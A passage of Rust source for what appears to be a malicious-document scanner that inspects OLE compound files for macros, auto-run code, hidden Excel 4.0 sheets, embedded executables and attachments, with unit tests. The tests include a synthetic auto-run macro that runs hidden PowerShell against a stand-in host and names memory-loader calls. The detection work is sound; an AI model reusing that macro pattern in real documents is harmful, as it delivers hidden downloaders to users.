        cfb.entries.len()
    ));
    if let Some(entry) = told_by {
        cx.out.field(if entry.kind == EntryKind::Root {
            format!("{what}: told by CLSID {root_class} of the root entry")
        } else {
            format!("{what}: told by the stream {}", entry.label())
        });
    }
    read_at(cx, data, "compound file header", 0, HEADER);
    if let Some(entry) = told_by {
        cfb.read_entry(entry, cx);
    }

    if let Some(entry) = named("EncryptedPackage") {
        cx.add(
            Med,
            "office-encrypted",
            CHECK,
            "password-protected Office document: its content cannot be inspected, here or by a mail gateway",
        );
        cfb.read_entry(entry, cx);
    }
    classes(data, Some(&cfb.entries), cx);
    if let Some(entry) = named("Equation Native")
        && !cx
            .out
            .findings
            .iter()
            .any(|f| f.description.starts_with("Equation Editor"))
    {
        cx.add(High, "ole-class", CHECK, NOTABLE_CLASSES[0].2);
        cfb.read_entry(entry, cx);
    }

    let mut modules: Vec<Module> = Vec::new();
    let mut source_bytes = 0;
    let mut unread = 0usize;
    for entry in streams.iter().copied() {
        let lower = entry.path.to_ascii_lowercase();
        let in_vba = lower.starts_with("vba/") || lower.contains("/vba/");
        let wanted = in_vba
            || [
                "\u{1}Ole10Native",
                "Workbook",
                "Book",
                "__substg1.0_37010102",
            ]
            .iter()
            .any(|n| entry.name.eq_ignore_ascii_case(n));
        if !wanted {
            continue;
        }
        // A stream is charged for the bytes read from it, not for the size
        // its directory entry declares.
        let limit = cx.room(MAX_ITEM);
        if limit == 0 {
            unread += 1;
            continue;
        }
        if in_vba {
            if source_bytes >= MAX_SOURCE {
                continue;
            }
            let stream = cfb.read(entry, limit);
            cx.charge(stream.len());
            let left = cx.room(MAX_SOURCE - source_bytes);
            for (packed, source) in module_sources(&stream, left) {
                source_bytes += source.len();
                cx.charge(source.len());
                let (text, exact) = match String::from_utf8(source) {
                    Ok(text) => (text, true),
                    Err(error) => (
                        String::from_utf8_lossy(error.as_bytes()).into_owned(),
                        false,
                    ),
                };
                modules.push(Module {
                    entry,
                    text,
                    exact,
                    packed,
                    packed_at: cfb.stream_offset(entry, &stream, packed, SOURCE_START),
                });
            }
        } else if entry.name.eq_ignore_ascii_case("\u{1}Ole10Native") {
            let stream = cfb.read(entry, limit);
            cx.charge(stream.len());
            if let Some((name, content)) = packaged_file(&stream) {
                cx.add(
                    if runs_when_opened(&name) { High } else { Med },
                    "ole-package",
                    CHECK,
                    format!(
                        "embedded file, written to disk when the object is opened: {} ({})",
                        shown(&name),
                        human_size(content.len() as u64)
                    ),
                );
                cfb.read_entry(entry, cx);
                // The file is the end of the stream; its label, its paths
                // and its size stand in front of it.
                if let Some(start) = offset_in(&stream, content).filter(|&start| start > 0) {
                    cfb.read_stream(
                        entry,
                        &stream,
                        "label, paths and size of the embedded file",
                        0,
                        start,
                        cx,
                    );
                    if !content.is_empty() {
                        cfb.read_stream(entry, &stream, "embedded file", start, content.len(), cx);
                    }
                }
                cx.nested(&name, content);
            }
        } else if entry.name.eq_ignore_ascii_case("Workbook")
            || entry.name.eq_ignore_ascii_case("Book")
        {
            let stream = cfb.read(entry, limit);
            cx.charge(stream.len());
            let (sheets, encrypted) = excel_sheets(&stream);
            if let Some((at, len)) = encrypted {
                cx.add(
                    Med,
                    "office-encrypted",
                    CHECK,
                    "encrypted workbook: with Excel's built-in default password it opens with no prompt, and its content is hidden from scanners",
                );
                cfb.read_stream(entry, &stream, "FILEPASS record", at, len, cx);
                cfb.read_entry(entry, cx);
            }
            for sheet in sheets.iter().filter(|sheet| sheet.is_macro()) {
                let hidden = sheet.hidden();
                cx.add(
                    if hidden { High } else { Med },
                    "office-xlm",
                    CHECK,
                    format!(
                        "Excel 4.0 macro sheet{}: {}",
                        if hidden { ", hidden" } else { "" },
                        shown(&sheet.name)
                    ),
                );
                cx.out.field(format!(
                    "BOUNDSHEET record: sheet type (dt) 0x{:02X}, where 0x01 is a macro sheet; hidden state (hsState) {}, where 0 is visible",
                    sheet.kind,
                    sheet.state & 3
                ));
                cfb.read_stream(entry, &stream, "BOUNDSHEET record", sheet.at, sheet.len, cx);
                cfb.read_entry(entry, cx);
            }
        } else {
            // An Outlook message's attachment: its name is in the same storage.
            let storage = entry.path.rsplit_once('/').map_or("", |(dir, _)| dir);
            let name_bytes = ["__substg1.0_3707001F", "__substg1.0_3704001F"]
                .iter()
                .find_map(|n| cfb.stream(&format!("{storage}/{n}")))
                .map(|e| (e, cfb.read(e, 1024)));
            let name = name_bytes
                .as_ref()
                .map(|(_, bytes)| {
                    String::from_utf16_lossy(
                        &bytes
                            .as_chunks::<2>()
                            .0
                            .iter()
                            .map(|b| u16::from_le_bytes(*b))
                            .collect::<Vec<_>>(),
                    )
                })
                .unwrap_or_else(|| "attachment".into());
            cx.add(
                if runs_when_opened(&name) { High } else { Info },
                "mail-attachment",
                CHECK,
                format!("attachment: {} ({})", shown(&name), human_size(entry.size)),
            );
            let content = cfb.read(entry, limit);
            cx.charge(content.len());
            cx.out.field(format!(
                "Stream Size {} in the directory entry of the attachment's data; {} bytes of it read",
                entry.size,
                content.len()
            ));
            cfb.read_entry(entry, cx);
            match &name_bytes {
                Some((name_entry, bytes)) if !bytes.is_empty() => {
                    cfb.read_stream(name_entry, bytes, "attachment name", 0, bytes.len(), cx);
                }
                Some((name_entry, _)) => cfb.read_entry(name_entry, cx),
                None => cx.out.field(
                    "no stream holds the attachment's name (__substg1.0_3707001F or __substg1.0_3704001F in the same storage)",
                ),
            }
            if !content.is_empty() {
                cfb.read_stream(entry, &content, "attachment data", 0, content.len(), cx);
            }
            cx.nested(&name, &content);
        }
    }
    if unread > 0 {
        cx.out.skip(
            CHECK,
            format!(
                "{unread} streams were not read (past {} read in all)",
                human_size(crate::formats::INNER_BUDGET as u64)
            ),
        );
    }
    check_macros(&modules, &cfb, cx);
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::evidence::{Evidence, Fact, Place};
    use crate::finding::{Finding, Out};
    use crate::strings::Pool;
    use crate::testutil::{CfbBuilder, PeBuilder, vba_compress};

    fn run(data: &[u8]) -> (Vec<String>, Vec<String>) {
        let (mut pool, mut out) = (Pool::new(), Out::default());
        check(data, &mut Cx::new(&mut pool, &mut out, true));
        (
            out.findings
                .iter()
                .map(|f| format!("{} {} {}", f.severity.as_str(), f.category, f.description))
                .collect(),
            pool.lines()
                .map(|l| String::from_utf8_lossy(l).into_owned())
                .collect(),
        )
    }

    fn has(findings: &[String], start: &str) -> bool {
        findings.iter().any(|f| f.starts_with(start))
    }

    #[test]
    fn streams_are_read_from_both_the_fat_and_the_mini_stream() {
        let big: Vec<u8> = (0..9000u32).map(|i| (i % 251) as u8).collect();
        let file = CfbBuilder::default()
            .stream("WordDocument", &big)
            .stream("Macros/VBA/dir", b"small one")
            .stream("Macros/PROJECT", b"another small stream")
            .build();
        let cfb = Cfb::parse(&file).unwrap();
        let paths: Vec<&str> = cfb.streams().map(|s| s.path.as_str()).collect();
        assert_eq!(paths, ["WordDocument", "Macros/VBA/dir", "Macros/PROJECT"]);
        assert_eq!(cfb.read(cfb.stream("WordDocument").unwrap(), MAX_ITEM), big);
        assert_eq!(
            cfb.read(cfb.stream("worddocument").unwrap(), 100),
            &big[..100]
        );
        assert_eq!(
            cfb.read(cfb.stream("Macros/VBA/dir").unwrap(), MAX_ITEM),
            b"small one"
        );
        assert_eq!(
            cfb.read(cfb.stream("Macros/PROJECT").unwrap(), MAX_ITEM),
            b"another small stream"
        );
    }

    #[test]
    fn the_modules_of_a_stream_share_one_budget() {
        let module = |name: &str| {
            let mut text = format!("Attribute VB_Name = \"{name}\"\r\n").into_bytes();
            text.extend_from_slice(&b"' padding to several chunks\r\n".repeat(600));
            text
        };
        let one = module("One");
        let mut stream = b"compiled code".to_vec();
        stream.extend_from_slice(&vba_compress(&one));
        // The source comes with the place of its compressed form: behind
        // the 13 bytes of compiled code.
        assert_eq!(module_sources(&stream, MAX_SOURCE), [(13, one.clone())]);
        // A budget inside the module stops at the end of a chunk.
        let got = module_sources(&stream, 5000);
        assert_eq!(got.len(), 1);
        assert!(got[0].1.len() < 5000 + 4096 && one.starts_with(&got[0].1));
        assert!(module_sources(&stream, 0).is_empty());

        // Forty modules in one stream: together they stay inside the budget,
        // give or take the chunk the last one ends in.
        let many = vba_compress(&one).repeat(40);
        let total = |budget| -> usize {
            module_sources(&many, budget)
                .iter()
                .map(|(_, source)| source.len())
                .sum()
        };
        assert!(total(MAX_SOURCE) > 4 * one.len());
        assert!(total(2 * one.len()) < 2 * one.len() + 4096);
    }

    #[test]
    fn damaged_source_is_cut_to_the_limit_too() {
        // Found by fuzzing: a chunk that ends in a copy token reaching back
        // further than the chunk has bytes. The output was returned as it
        // stood, past the limit the caller gave.
        let damaged = [
            0x01, 0x2f, 0xb0, 0x00, 0x23, 0x61, 0x61, 0x61, 0x62, 0x63, 0x64, 0x65, 0x82, 0x66,
            0x00, 0x70, 0x61, 0x67, 0x68, 0x69, 0x6a, 0x01, 0x38, 0x08, 0x61, 0x6b, 0x6c, 0x00,
            0x30, 0x6d, 0x6e, 0x6f, 0x70, 0x3a, 0x71, 0x02, 0x70, 0x04, 0x10, 0x72, 0x73, 0x74,
            0x75, 0x76, 0x10, 0x77, 0x78, 0x79, 0x7a, 0x00, 0x3c,
        ];
        let whole = vba_decompress(&damaged, MAX_SOURCE);
        assert!(whole.len() > 100, "{}", whole.len());
        for limit in 0..=whole.len() {
            assert_eq!(vba_decompress(&damaged, limit), &whole[..limit]);
        }
    }

    #[test]
    fn compressed_source_round_trips_and_copy_tokens_are_followed() {
        let text = b"Attribute VB_Name = \"Module1\"\r\nSub Hello()\r\nEnd Sub\r\n".repeat(200);
        assert_eq!(vba_decompress(&vba_compress(&text), MAX_SOURCE), text);
        // The worked example of the format's specification: literals and
        // copy tokens, with the token layout changing as the chunk fills.
        let spec = [
            0x01, 0x2f, 0xb0, 0x00, 0x23, 0x61, 0x61, 0x61, 0x62, 0x63, 0x64, 0x65, 0x82, 0x66,
            0x00, 0x70, 0x61, 0x67, 0x68, 0x69, 0x6a, 0x01, 0x38, 0x08, 0x61, 0x6b, 0x6c, 0x00,
            0x30, 0x6d, 0x6e, 0x6f, 0x70, 0x06, 0x71, 0x02, 0x70, 0x04, 0x10, 0x72, 0x73, 0x74,
            0x75, 0x76, 0x10, 0x77, 0x78, 0x79, 0x7a, 0x00, 0x3c,
        ];
        assert_eq!(
            vba_decompress(&spec, MAX_SOURCE),
            b"#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa"
        );
        // Damage ends the output; it does not panic or run away.
        for cut in 0..spec.len() {
            vba_decompress(&spec[..cut], MAX_SOURCE);
        }
        assert!(vba_decompress(&[1, 0x03, 0xb0, 0x01, 0xff, 0xff], 16).is_empty());
        assert!(vba_decompress(b"\x02abc", 16).is_empty());

        // A chunk stored as it is, then a compressed one.
        let raw: Vec<u8> = (0..4096u32).map(|i| b'a' + (i % 26) as u8).collect();
        let mut stored = vec![0x01, 0xff, 0x3f];
        stored.extend_from_slice(&raw);
        stored.extend_from_slice(&vba_compress(b"tail")[1..]);
        let mut expected = raw.clone();
        expected.extend_from_slice(b"tail");
        assert_eq!(vba_decompress(&stored, MAX_SOURCE), expected);
        assert_eq!(vba_decompress(&stored, 100), &raw[..100]);
    }

    const MACRO: &str = "Attribute VB_Name = \"ThisDocument\"\r\n\
        Private Declare PtrSafe Function VirtualAlloc Lib \"kernel32\" (ByVal a As LongPtr) As LongPtr\r\n\
        Sub Document_Open()\r\n\
        Dim sh As Object\r\n\
        Set sh = CreateObject(\"WScript.Shell\")\r\n\
        sh.Run \"powershell -nop -w hidden http://files.example.test/stage\"\r\n\
        Set x = CreateObject(\"MSXML2.XMLHTTP\")\r\n\
        End Sub\r\n";

    fn module_stream(source: &str) -> Vec<u8> {
        // Compiled code comes first in a module stream.
        let mut stream = vec![0x01, 0x16, 0x03, 0x00, 0x00, 0xf0, 0x00, 0x00];
        stream.extend(std::iter::repeat_n(0xa5, 700));
        stream.extend(vba_compress(source.as_bytes()));
        stream
    }

    #[test]
    fn macros_are_decompressed_and_what_they_do_is_named() {
        let file = CfbBuilder::default()
            .stream("WordDocument", &[0u8; 5000])
            .stream("Macros/VBA/ThisDocument", &module_stream(MACRO))
            .stream(
                "Macros/VBA/_VBA_PROJECT",
                &[0xcc, 0x61, 0xff, 0xff, 0, 0, 0],
            )
            .build();
        let (findings, pool) = run(&file);
        for start in [
            "INFO ole-info Word document: 3 streams",
            "MED office-macro VBA macros: 1 modules, 8 lines (ThisDocument)",
            "HIGH macro-autorun macro that runs by itself when the document is opened or closed: document_open",
            "HIGH macro-exec macro starts programs: wscript.shell, powershell",
            "HIGH macro-download macro fetches or writes files: msxml2.xmlhttp",
            "HIGH macro-memory macro calls Windows memory and thread functions, as an in-memory code loader does: virtualalloc",
        ] {
            assert!(has(&findings, start), "missing {start:?} in {findings:#?}");
        }
        assert!(
            pool.iter()
                .any(|l| l.contains("powershell -nop -w hidden http://files.example.test/stage")),
            "{pool:#?}"
        );
    }

    #[test]
    fn streams_are_charged_for_what_is_read_and_unpacked() {
        let module = module_stream(MACRO);
        let file = CfbBuilder::default()
            .stream("WordDocument", &[0u8; 5000])
            .stream("Macros/VBA/ThisDocument", &module)
            .build();
        let (mut pool, mut out) = (Pool::new(), Out::default());
        let mut cx = Cx::new(&mut pool, &mut out, true);
        check(&file, &mut cx);
        // The module's stream and the source it unpacks to: not the
        // document's text, which the plain strings pass has read.
        assert_eq!(
            cx.budget,
            crate::formats::INNER_BUDGET - module.len() - MACRO.len()
        );

        // With the budget spent, nothing is read and the report says so.
        let (mut pool, mut out) = (Pool::new(), Out::default());
        let mut cx = Cx::new(&mut pool, &mut out, true);
        cx.budget = 0;
        check(&file, &mut cx);
        assert!(!out.findings.iter().any(|f| f.category == "office-macro"));
        assert_eq!(
            out.skipped[0].reason,
            "1 streams were not read (past 64.0 MB read in all)"
        );
    }

    #[test]
    fn a_harmless_macro_is_reported_as_present_and_no_more() {
        let source = "Attribute VB_Name = \"Module1\"\r\nSub FormatTable()\r\n\
                      Selection.Font.Bold = True\r\nMsgBox \"reshelled\"\r\nEnd Sub\r\n";
        let file = CfbBuilder::default()
            .stream("VBA/Module1", &module_stream(source))
            .build();
        let (findings, _) = run(&file);
        assert_eq!(
            findings,
            [
                "INFO ole-info VBA project: 1 streams",
                "MED office-macro VBA macros: 1 modules, 5 lines (Module1)"
            ]
        );
    }

    #[test]
    fn obfuscation_by_character_codes() {
        let mut source = String::from("Attribute VB_Name = \"M\"\r\nSub AutoOpen()\r\ns = ");
        for i in 0..24 {
            source.push_str(&format!("Chr({}) & ", 65 + i));
        }
        source.push_str("\"\"\r\nEnd Sub\r\n");
        let file = CfbBuilder::default()
            .stream("VBA/M", &module_stream(&source))
            .build();
        let (findings, _) = run(&file);
        assert!(has(&findings, "MED macro-autorun"), "{findings:#?}");
        assert!(has(
            &findings,
            "MED macro-obfuscation macro builds its strings at run time (24 character-code calls)"
        ));
    }

    fn package(name: &str, content: &[u8]) -> Vec<u8> {
        let mut s = vec![0u8; 4];
        s.extend_from_slice(&[2, 0]);
        s.extend_from_slice(b"label\0");
        s.extend_from_slice(name.as_bytes());
        s.push(0);
        s.extend_from_slice(&[0, 0, 3, 0]);
        let temp = b"C:\\Temp\\x\0";
        s.extend_from_slice(&(temp.len() as u32).to_le_bytes());
        s.extend_from_slice(temp);
        s.extend_from_slice(&(content.len() as u32).to_le_bytes());
        s.extend_from_slice(content);
        s
    }

    #[test]
    fn an_embedded_file_is_named_and_looked_into() {
        let pe = PeBuilder::default().build();
        let file = CfbBuilder::default()
            .stream(
                "\u{1}Ole10Native",
                &package("C:\\Users\\a\\invoice.pdf.exe", &pe),
            )
            .build();
        let (findings, _) = run(&file);
        assert!(
            has(
                &findings,
                "HIGH ole-package embedded file, written to disk when the object is opened: C:\\Users\\a\\invoice.pdf.exe"
            ),
            "{findings:#?}"
        );
        assert!(has(
            &findings,
            "MED inner-pe C:\\Users\\a\\invoice.pdf.exe: a Windows program (PE)"
        ));
        assert_eq!(
            packaged_file(b"\x00\x00\x00\x00\x02\x00no terminator"),
            None
        );
    }

    #[test]
    fn object_classes_and_equation_streams() {
        let mut ole_stream = vec![1, 0, 0, 2];
        ole_stream.extend_from_slice(&NOTABLE_CLASSES[1].0);
        let file = CfbBuilder::default()
            .stream("\u{1}Ole", &ole_stream)
            .stream("Equation Native", &[0x1c, 0, 0, 0, 2, 0])
            .stream("EncryptedPackage", &[0u8; 64])
            .build();
        let (findings, _) = run(&file);
        for start in [
            "HIGH ole-class OLE link object (StdOleLink)",
            "HIGH ole-class Equation Editor 3.0 object",
            "MED office-encrypted password-protected Office document",
        ] {
            assert!(has(&findings, start), "missing {start:?} in {findings:#?}");
        }
        assert_eq!(
            clsid_text(&NOTABLE_CLASSES[0].0),
            "{0002CE02-0000-0000-C000-000000000046}"
        );
        assert_eq!(
            clsid_text(&NOTABLE_CLASSES[2].0),
            "{79EAC9E0-BAF9-11CE-8C82-00AA004BA90B}"
        );
    }

    fn record(id: u16, body: &[u8]) -> Vec<u8> {
        let mut r = id.to_le_bytes().to_vec();
        r.extend_from_slice(&(body.len() as u16).to_le_bytes());
        r.extend_from_slice(body);
        r
    }

    fn boundsheet(name: &str, kind: u8, hidden: u8) -> Vec<u8> {
        let mut body = vec![0, 0, 0, 0, hidden, kind, name.len() as u8, 0];
        body.extend_from_slice(name.as_bytes());
        record(0x0085, &body)
    }

    #[test]
    fn hidden_excel_4_macro_sheets_and_encryption() {
        let mut workbook = record(0x0809, &[0, 6, 5, 0, 0, 0, 0, 0]);
        workbook.extend(record(0x002f, &[1, 0, 1, 0, 1, 0]));
        workbook.extend(boundsheet("Sheet1", 0, 0));
        workbook.extend(boundsheet("Macro1", 1, 2));
        workbook.extend(boundsheet("Shown", 1, 0));
        workbook.extend(record(0x000a, &[]));
        workbook.extend(boundsheet("AfterTheEnd", 1, 0));
        let file = CfbBuilder::default().stream("Workbook", &workbook).build();
        let (findings, _) = run(&file);
        assert_eq!(
            findings,
            [
                "INFO ole-info Excel workbook: 1 streams",
                "MED office-encrypted encrypted workbook: with Excel's built-in default password it opens with no prompt, and its content is hidden from scanners",
                "HIGH office-xlm Excel 4.0 macro sheet, hidden: Macro1",
                "MED office-xlm Excel 4.0 macro sheet: Shown",
            ]
        );
    }

    #[test]
    fn a_message_attachment_is_named_and_opened() {
        let name: Vec<u8> = "statement.js"
            .encode_utf16()
            .flat_map(u16::to_le_bytes)
            .collect();
        let file = CfbBuilder::default()
            .stream("__substg1.0_0037001F", b"S\0u\0b\0")
            .stream("__attach_version1.0_#00000000/__substg1.0_3707001F", &name)
            .stream(
                "__attach_version1.0_#00000000/__substg1.0_37010102",
                b"var u = 'http://files.example.test/next';",
            )
            .build();
        let (findings, pool) = run(&file);
        assert!(has(&findings, "INFO ole-info Outlook message: 3 streams"));
        assert!(has(
            &findings,
            "HIGH mail-attachment attachment: statement.js (41 B)"
        ));
        assert!(
            pool.iter()
                .any(|l| l.contains("http://files.example.test/next"))
        );
    }

    #[test]
    fn damage_never_panics_or_hangs() {
        let file = CfbBuilder::default()
            .stream("WordDocument", &[7u8; 6000])
            .stream("Macros/VBA/ThisDocument", &module_stream(MACRO))
            .build();
        for cut in (0..file.len()).step_by(37) {
            run(&file[..cut]);
        }
        // Every table entry pointing at itself or at sector 0.
        for fill in [0u8, 1, 0xff] {
            let mut bad = file.clone();
            for b in bad[0x2c..0x200].iter_mut() {
                *b = fill;
            }
            run(&bad);
            let mut bad = file.clone();
            for b in bad[512..].iter_mut().step_by(3) {
                *b = fill;
            }
            run(&bad);
        }
        let (findings, _) = run(&file[..600]);
        assert!(has(&findings, "LOW ole-damaged") || has(&findings, "INFO ole-info"));
    }

    /// The findings of the check on `data`, read as the file itself.
    fn found(data: &[u8]) -> Vec<Finding> {
        let (mut pool, mut out) = (Pool::new(), Out::default());
        check(data, &mut Cx::new(&mut pool, &mut out, true));
        out.findings
    }

    /// The evidence of the first finding of `category`.
    fn evidence_of<'a>(findings: &'a [Finding], category: &str) -> &'a Evidence {
        findings
            .iter()
            .find(|f| f.category == category)
            .and_then(|f| f.evidence.as_deref())
            .unwrap_or_else(|| panic!("no evidence for {category} in {findings:#?}"))
    }

    /// The file's bytes at the place a finding noted as `part`.
    fn place<'a>(file: &'a [u8], evidence: &Evidence, part: &str) -> &'a [u8] {
        let spot = evidence
            .spots
            .iter()
            .find(|s| s.part == part)
            .unwrap_or_else(|| panic!("no place {part:?} in {:#?}", evidence.spots));
        assert!(spot.read && !spot.wide, "{spot:?}");
        &file[spot.offset..spot.offset + spot.len]
    }

    fn facts(evidence: &Evidence) -> Vec<(Fact, &str)> {
        evidence
            .facts
            .iter()
            .map(|(fact, text)| (*fact, text.as_str()))
            .collect()
    }

    fn utf16(text: &str) -> Vec<u8> {
        text.encode_utf16().flat_map(u16::to_le_bytes).collect()
    }

    /// True when `entry` is the 128 bytes of a stream's directory entry
    /// that has this name.
    fn is_entry_of(entry: &[u8], name: &str) -> bool {
        let name = utf16(name);
        entry.len() == 128
            && entry.starts_with(&name)
            && entry[name.len()..0x40].iter().all(|&b| b == 0)
            && entry[0x42] == 2
    }

    #[test]
    fn every_directory_entry_is_placed_where_the_file_holds_it() {
        // Ten entries: more than the four that one sector holds.
        let file = CfbBuilder::default()
            .stream("WordDocument", &[1u8; 5000])
            .stream("Macros/VBA/ThisDocument", &module_stream(MACRO))
            .stream("Macros/VBA/dir", b"small one")
            .stream("Macros/PROJECT", b"another small stream")
            .stream("ObjectPool/_1/\u{1}Ole", &[2u8; 20])
            .build();
        let cfb = Cfb::parse(&file).unwrap();
        assert_eq!(
            cfb.entries.iter().filter(|e| !e.name.is_empty()).count(),
            10
        );
        for (id, entry) in cfb.entries.iter().enumerate() {
            assert_eq!(entry.id, id);
            let at = entry.at.unwrap();
            assert!(
                file[at..at + 128].starts_with(&utf16(&entry.name)),
                "entry {id} ({}) is not at {at}",
                entry.name
            );
            // The builder writes the directory's sectors one after another.
            let first = (u32_at(&file, 0x30).unwrap() as usize + 1) * 512;
            assert_eq!(at, first + id * 128);
            if !entry.name.is_empty() {
                assert_eq!(u32_at(&file, at + 0x74), Some(entry.start));
            }
        }
        // A directory whose chain ends after its first sector has the four
        // entries of that sector, each still at its place.
        let mut short = file.clone();
        let fat = (u32_at(&file, 0x4c).unwrap() as usize + 1) * 512;
        let directory = u32_at(&file, 0x30).unwrap() as usize;
        short[fat + directory * 4..][..4].copy_from_slice(&0xffff_fffe_u32.to_le_bytes());
        let cfb = Cfb::parse(&short).unwrap();
        assert_eq!(cfb.entries.len(), 4);
        for entry in &cfb.entries {
            let at = entry.at.unwrap();
            assert!(short[at..at + 128].starts_with(&utf16(&entry.name)));
        }
    }

    #[test]
    fn an_auto_run_macro_shows_its_stream_and_the_keyword() {
        let file = CfbBuilder::default()
            .stream("WordDocument", &[0u8; 5000])
            .stream("Macros/VBA/ThisDocument", &module_stream(MACRO))
            .build();
        let findings = found(&file);
        let evidence = evidence_of(&findings, "macro-autorun");
        // The procedure's name, as the source writes it, at its place in
        // the decompressed source.
        assert_eq!(evidence.matches.len(), 1, "{evidence:#?}");
        let keyword = &evidence.matches[0];
        assert_eq!(keyword.part, "procedure name document_open");
        assert_eq!(keyword.bytes, b"Document_Open");
        assert_eq!(
            keyword.place,
            Place::Inner {
                label: "stream Macros/VBA/ThisDocument, decompressed".to_string(),
                offset: Some(MACRO.find("Document_Open").unwrap() as u64),
            }
        );
        assert!(keyword.read);
        // The stream that holds the module, by its entry in the directory.
        assert_eq!(evidence.spots.len(), 1, "{evidence:#?}");
        assert!(is_entry_of(
            place(
                &file,
                evidence,
                "directory entry 4 (Macros/VBA/ThisDocument)"
            ),
            "ThisDocument"
        ));
    }

    #[test]
    fn macro_keywords_are_each_shown_in_the_module_that_has_them() {
        let second = "Attribute VB_Name = \"Helper\"\r\nSub Fetch()\r\n\
                      URLDownloadToFile 0, a, b, 0, 0\r\nEnd Sub\r\n";
        let file = CfbBuilder::default()
            .stream("Macros/VBA/ThisDocument", &module_stream(MACRO))
            .stream("Macros/VBA/Helper", &module_stream(second))
            .build();
        let findings = found(&file);
        let evidence = evidence_of(&findings, "macro-exec");
        let shown: Vec<(&str, &[u8])> = evidence
            .matches
            .iter()
            .map(|m| (m.part.as_str(), m.bytes.as_slice()))
            .collect();
        assert_eq!(
            shown,
            [
                ("keyword wscript.shell", &b"WScript.Shell"[..]),
                ("keyword powershell", &b"powershell"[..]),
            ]
        );
        for m in &evidence.matches {
            let Place::Inner {
                label,
                offset: Some(offset),
            } = &m.place
            else {
                panic!("{m:#?}");
            };
            assert_eq!(label, "stream Macros/VBA/ThisDocument, decompressed");
            let at = *offset as usize;
            assert_eq!(MACRO.as_bytes()[at..at + m.len], m.bytes);
        }
        // The second module's keyword is shown in the second module, with
        // that module's directory entry.
        let evidence = evidence_of(&findings, "macro-download");
        let helper = evidence
            .matches
            .iter()
            .find(|m| m.part == "keyword urldownloadtofile")
            .unwrap();
        assert_eq!(
            helper.place,
            Place::Inner {
                label: "stream Macros/VBA/Helper, decompressed".to_string(),
                offset: Some(second.find("URLDownloadToFile").unwrap() as u64),
            }
        );
        assert!(is_entry_of(
            place(&file, evidence, "directory entry 4 (Macros/VBA/Helper)"),
            "Helper"
        ));
        assert!(is_entry_of(
            place(
                &file,
                evidence,
                "directory entry 3 (Macros/VBA/ThisDocument)"
            ),
            "ThisDocument"
        ));
    }

    #[test]
    fn the_macro_summary_counts_the_modules_and_shows_where_their_source_is_stored() {
        // One module small enough for the mini stream, one in sectors of
        // its own.
        let mut long = String::from("Attribute VB_Name = \"Long\"\r\n");
        long.push_str(&"' a line of comment\r\n".repeat(300));
        let (small, large) = (module_stream(MACRO), module_stream(&long));
        assert!(small.len() < 4096 && large.len() > 4096);
        let file = CfbBuilder::default()
            .stream("VBA/ThisDocument", &small)
            .stream("VBA/Long", &large)
            .build();
        let findings = found(&file);
        let evidence = evidence_of(&findings, "office-macro");
        assert_eq!(
            facts(evidence),
            [
                (
                    Fact::Measured,
                    "2 module(s) with source, 309 line(s) of it that are not blank; any macro source is reported"
                ),
                (
                    Fact::Read,
                    &*format!(
                        "module ThisDocument: {} bytes of source, stored compressed from offset 708 of stream VBA/ThisDocument",
                        MACRO.len()
                    )
                ),
                (
                    Fact::Read,
                    &*format!(
                        "module Long: {} bytes of source, stored compressed from offset 708 of stream VBA/Long",
                        long.len()
                    )
                ),
            ]
        );
        // The compiled code of a test module is 708 bytes; the compressed
        // source starts behind it.
        for (stream, name, id) in [(&small, "ThisDocument", 2), (&large, "Long", 3)] {
            let start = place(
                &file,
                evidence,
                &format!("start of the compressed source in stream VBA/{name}"),
            );
            assert_eq!(start, &stream[708..720]);
            assert_eq!(start[0], 1);
            assert_eq!(&start[3..], b"\x00Attribut");
            assert!(is_entry_of(
                place(
                    &file,
                    evidence,
                    &format!("directory entry {id} (VBA/{name})")
                ),
                name
            ));
        }
    }

    #[test]
    fn character_code_calls_are_counted_against_the_limit() {
        let mut source = String::from("Attribute VB_Name = \"M\"\r\nSub Build()\r\ns = ");
        for i in 0..24 {
            source.push_str(&format!("Chr({}) & ", 65 + i));
        }
        source.push_str("StrReverse(\"x\")\r\nEnd Sub\r\n");
        let file = CfbBuilder::default()
            .stream("VBA/M", &module_stream(&source))
            .build();
        let findings = found(&file);
        let evidence = evidence_of(&findings, "macro-obfuscation");
        assert_eq!(
            facts(evidence),
            [(
                Fact::Measured,
                "24 call(s) of Chr, ChrW or Chr$ in the source of all modules; 20 or more are reported, and so is any use of StrReverse or CallByName"
            )]
        );
        let shown: Vec<(&str, &[u8], Place)> = evidence
            .matches
            .iter()
            .map(|m| (m.part.as_str(), m.bytes.as_slice(), m.place.clone()))
            .collect();
        let inner = |word: &str| Place::Inner {
            label: "stream VBA/M, decompressed".to_string(),
            offset: Some(source.find(word).unwrap() as u64),
        };
        assert_eq!(
            shown,
            [
                ("first character-code call", &b"Chr("[..], inner("Chr(")),
                (
                    "keyword strreverse",
                    &b"StrReverse"[..],
                    inner("StrReverse")
                ),
            ]
        );
        assert!(is_entry_of(
            place(&file, evidence, "directory entry 2 (VBA/M)"),
            "M"
        ));
    }

    #[test]
    fn source_that_is_not_utf8_says_its_bytes_were_replaced() {
        let mut source =
            b"Attribute VB_Name = \"M\"\r\n' caf\xe9\r\nSub AutoOpen()\r\nEnd Sub\r\n".to_vec();
        let mut stream = vec![0u8; 16];
        stream.extend(vba_compress(&source));
        let file = CfbBuilder::default().stream("VBA/M", &stream).build();
        let findings = found(&file);
        let evidence = evidence_of(&findings, "macro-autorun");
        let Place::Inner {
            label,
            offset: Some(offset),
        } = &evidence.matches[0].place
        else {
            panic!("{evidence:#?}");
        };
        assert_eq!(
            label,
            "stream VBA/M, decompressed, with the bytes that are not UTF-8 replaced"
        );
        // The offset is one in the text as shown: the byte that was
        // replaced takes three there.
        source.splice(31..32, "\u{fffd}".bytes());
        assert_eq!(&source[*offset as usize..][..8], b"AutoOpen");
        assert_eq!(evidence.matches[0].bytes, b"AutoOpen");
    }

    #[test]
    fn an_embedded_file_shows_its_directory_entry_its_header_and_its_bytes() {
        let pe = PeBuilder::default().build();
        let stream = package("C:\\Users\\a\\invoice.pdf.exe", &pe);
        let file = CfbBuilder::default()
            .stream("\u{1}Ole10Native", &stream)
            .build();
        let findings = found(&file);
        let evidence = evidence_of(&findings, "ole-package");
        assert!(evidence.matches.is_empty(), "{evidence:#?}");
        assert!(is_entry_of(
            place(&file, evidence, "directory entry 1 (\u{1}Ole10Native)"),
            "\u{1}Ole10Native"
        ));
        let header = place(
            &file,
            evidence,
            "label, paths and size of the embedded file in stream \u{1}Ole10Native",
        );
